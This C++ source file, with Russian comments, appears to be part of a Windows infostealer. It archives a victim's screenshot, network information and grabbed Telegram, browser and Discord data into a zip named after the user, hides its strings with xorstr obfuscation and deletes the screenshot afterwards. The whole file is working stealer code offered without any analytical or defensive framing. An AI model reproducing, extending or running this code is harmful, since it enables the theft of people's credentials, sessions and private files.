#include "../include/zip.h"
#include "screenshot.h"
#include <filesystem>
#include <fstream>
#include <vector>
#include <windows.h>
#include "network.h"
#include "utils/utils.h"
#include "xorstr.h"

namespace fs = std::filesystem;

extern std::string BASE_PATH;

bool create_archive(const std::string& archive_path, const std::string& username) {
    mz_zip_archive zip;
    memset(&zip, 0, sizeof(zip));

    if (!mz_zip_writer_init_file(&zip, archive_path.c_str(), 0)) {
        return false;
    }

    std::string folder_name = username + xorstr("\\");
    add_folder_to_zip(zip, folder_name);

    // Добавляем скриншот, если он есть
    // (Код скриншота тут можно убрать, если мы сохраняем его в папку BASE_PATH заранее, 
    //  тогда add_directory_to_zip сам его заберет, но лучше оставить как есть для надежности)
    add_screenshot_to_zip(zip, folder_name);

    // Добавляем network_info
    std::string network_info_path = BASE_PATH + xorstr("\\network_info.txt");
    if (fs::exists(network_info_path)) {
        add_file_to_zip(zip, network_info_path, folder_name + xorstr("network_info.txt"));
    }

    // Добавляем Telegram
    std::string telegram_grab_path = BASE_PATH + xorstr("\\TelegramGrab");
    if (fs::exists(telegram_grab_path)) {
        add_directory_to_zip(zip, telegram_grab_path, folder_name + xorstr("TelegramGrab"));
    }

    // --- ВАЖНО: Добавляем Браузеры ---
    std::string browsers_path = BASE_PATH + xorstr("\\Browser");
    if (fs::exists(browsers_path)) {
        // Рекурсивно добавляем папку Browser в архив
        add_directory_to_zip(zip, browsers_path, folder_name + xorstr("Browser"));
    }
    // ---------------------------------

    std::string discord_path = BASE_PATH + xorstr("\\Discord");
    if (fs::exists(discord_path)) {
        add_directory_to_zip(zip, discord_path, folder_name + xorstr("Discord"));
    }

    if (!mz_zip_writer_finalize_archive(&zip)) {
        mz_zip_writer_end(&zip);
        return false;
    }

    mz_zip_writer_end(&zip);
    return true;
}

void add_folder_to_zip(mz_zip_archive& zip, const std::string& folder_name) {
    mz_zip_writer_add_mem(&zip, folder_name.c_str(), nullptr, 0, MZ_BEST_COMPRESSION);
}

void add_screenshot_to_zip(mz_zip_archive& zip, const std::string& folder_name) {
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);

    std::string screenshot_path = BASE_PATH + xorstr("\\screenshot.png");

    if (SaveScreenshotAsPNG(screenshot_path.c_str(), screenWidth, screenHeight)) {
        std::ifstream file(screenshot_path, std::ios::binary);
        if (!file) {
            return;
        }

        file.seekg(0, std::ios::end);
        size_t file_size = file.tellg();
        file.seekg(0, std::ios::beg);

        std::vector<char> buffer(file_size);
        file.read(buffer.data(), file_size);

        std::string screenshot_name_in_zip = folder_name + xorstr("screenshot.png");
        mz_zip_writer_add_mem(&zip, screenshot_name_in_zip.c_str(), buffer.data(), file_size, MZ_BEST_COMPRESSION);

        file.close();
        fs::remove(screenshot_path);
    }
}

bool add_file_to_zip(mz_zip_archive& zip, const std::string& file_path, const std::string& zip_path) {
    std::ifstream file(file_path, std::ios::binary);
    if (!file) {
        return false;
    }

    file.seekg(0, std::ios::end);
    size_t file_size = file.tellg();
    file.seekg(0, std::ios::beg);

    std::vector<char> file_data(file_size);
    file.read(file_data.data(), file_size);

    if (!mz_zip_writer_add_mem(&zip, zip_path.c_str(), file_data.data(), file_size, MZ_BEST_COMPRESSION)) {
        file.close();
        return false;
    }

    file.close();
    return true;
}

bool add_data_to_zip(mz_zip_archive& zip, const char* data, size_t data_size, const std::string& file_name_in_zip) {
    if (!mz_zip_writer_add_mem(&zip, file_name_in_zip.c_str(), data, data_size, MZ_BEST_COMPRESSION)) {
        return false;
    }
    return true;
}

bool add_directory_to_zip(mz_zip_archive& zip, const std::string& dir_path, const std::string& prefix_in_zip) {
    if (!fs::exists(dir_path)) {
        return false;
    }

    bool success = true;

    std::string dir_in_zip = prefix_in_zip + xorstr("\\");
    mz_zip_writer_add_mem(&zip, dir_in_zip.c_str(), nullptr, 0, MZ_BEST_COMPRESSION);

    for (const auto& entry : fs::recursive_directory_iterator(dir_path)) {
        if (fs::is_regular_file(entry)) {
            std::string file_path = entry.path().string();
            std::string relative_path = prefix_in_zip + xorstr("\\") + fs::relative(entry.path(), dir_path).string();

            if (!add_file_to_zip(zip, file_path, relative_path)) {
                success = false;
            }
        }
        else if (fs::is_directory(entry)) {
            std::string subdir_in_zip = prefix_in_zip + xorstr("\\") + fs::relative(entry.path(), dir_path).string() + xorstr("\\");
            mz_zip_writer_add_mem(&zip, subdir_in_zip.c_str(), nullptr, 0, MZ_BEST_COMPRESSION);
        }
    }

    return success;
}